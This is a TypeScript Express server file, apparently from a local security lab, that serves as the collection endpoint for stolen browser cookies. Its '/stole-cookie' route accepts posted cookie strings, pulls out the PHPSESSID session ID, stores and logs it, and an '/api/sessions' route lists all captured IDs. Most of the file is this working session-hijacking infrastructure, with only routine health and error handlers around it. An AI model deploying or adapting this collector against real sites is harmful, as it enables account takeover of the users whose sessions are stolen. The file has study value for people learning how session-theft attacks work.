import express, { type NextFunction, type Request, type Response } from 'express';
import cors, { type CorsOptions } from 'cors';
import { getCookieValue } from './cookie.js';

const sessionIds = new Set<string>();

const app = express();
const PORT = Number(process.env.PORT) || 3000;

const corsOptions: CorsOptions = {
  origin: 'http://localhost:5173',
  methods: ['GET'],
};

app.use(cors(corsOptions));

app.use(express.json());
app.use(express.text());

app.get('/health', (_req: Request, res: Response) => {
  res.json({ status: 'ok', timestamp: new Date().toISOString() });
});

app.get('/api/sessions', (req: Request, res: Response) => {
  res.json({
    status: 'ok',
    data: [...sessionIds],
  });
});

app.post('/stole-cookie', (req: Request, res: Response) => {
  const cookies = req.body;
  const sessionId = getCookieValue(cookies, 'PHPSESSID');
  if (sessionId) {
    sessionIds.add(sessionId);
  }
  console.log(`Current sessionId: ${sessionId}`);
  console.log(`Total sessionIds: ${[...sessionIds]}`);
  res.status(200).json({
    status: 'ok',
  });
});

// 404 處理（Express 5 建議直接不帶路徑，避免 path-to-regexp 新版萬用字元語法差異）
app.use((_req: Request, res: Response) => {
  res.status(404).json({ error: 'Not Found' });
});

// 全域錯誤處理（必須保留 4 個參數）
app.use((err: Error, _req: Request, res: Response, _next: NextFunction) => {
  console.error(err);
  res.status(500).json({ error: err.message || 'Internal Server Error' });
});

app.listen(PORT, () => {
  console.log(`Server is running at http://localhost:${PORT}`);
});
